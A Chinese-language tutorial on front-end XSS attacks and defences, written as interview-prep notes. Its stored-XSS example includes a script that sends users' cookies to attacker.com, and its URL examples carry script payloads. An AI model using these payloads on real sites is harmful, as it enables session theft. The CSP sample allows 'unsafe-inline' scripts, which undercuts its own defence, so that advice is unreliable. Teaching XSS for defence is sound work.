# 前端安全 - XSS 攻击

## XSS 是什么

Cross-Site Scripting（跨站脚本攻击）

攻击者向网页中注入恶意脚本代码，当用户访问时，脚本被执行

## XSS 攻击类型

### 1. 存储型 XSS

```html
<!-- 攻击者提交恶意内容，存储到服务器 -->
<!-- 所有访问该内容的用户都会受害 -->

<!-- 例如：评论功能 -->
<script>
  // 窃取用户 cookie
  fetch('http://attacker.com?cookie=' + document.cookie);
</script>
```

### 2. 反射型 XSS

```javascript
// URL 参数中的恶意代码被服务器返回

// 恶意 URL
http://example.com/search?q=<script>alert(1)</script>

// 服务器直接返回参数内容
```

### 3. DOM 型 XSS

```javascript
// 纯前端漏洞，恶意代码通过 DOM 操作执行

// 页面中的代码
const params = new URLSearchParams(location.search);
document.write(params.get('redirect'));

// 恶意 URL
http://example.com?redirect=<script>alert(1)</script>
```

## XSS 防御

### 1. 转义

```javascript
function escapeHtml(str) {
  const map = {
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#x27;',
    '&': '&amp;'
  };
  return str.replace(/[<>"'&]/g, c => map[c]);
}

// 使用
const safe = escapeHtml(userInput);
element.textContent = safe;
```

### 2. CSP (内容安全策略)

```http
# HTTP 响应头
Content-Security-Policy: 
  default-src 'self';
  script-src 'self' 'unsafe-inline';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https:;
  font-src 'self';
```

### 3. HttpOnly Cookie

```http
# 设置 Cookie
Set-Cookie: session=xxx; HttpOnly; Secure; SameSite=Strict
```

### 4. 输入验证

```javascript
// 白名单验证
function validateInput(input) {
  const allowed = /^[a-zA-Z0-9]+$/;
  return allowed.test(input);
}
```

## 面试常考点

### 1. XSS vs CSRF

```javascript
/*
XSS:
- 注入恶意脚本
- 窃取用户数据
- 防范：转义、CSP、HttpOnly

CSRF:
- 伪造用户请求
- 执行非用户意愿的操作
- 防范：CSRF Token、SameSite Cookie
*/
```
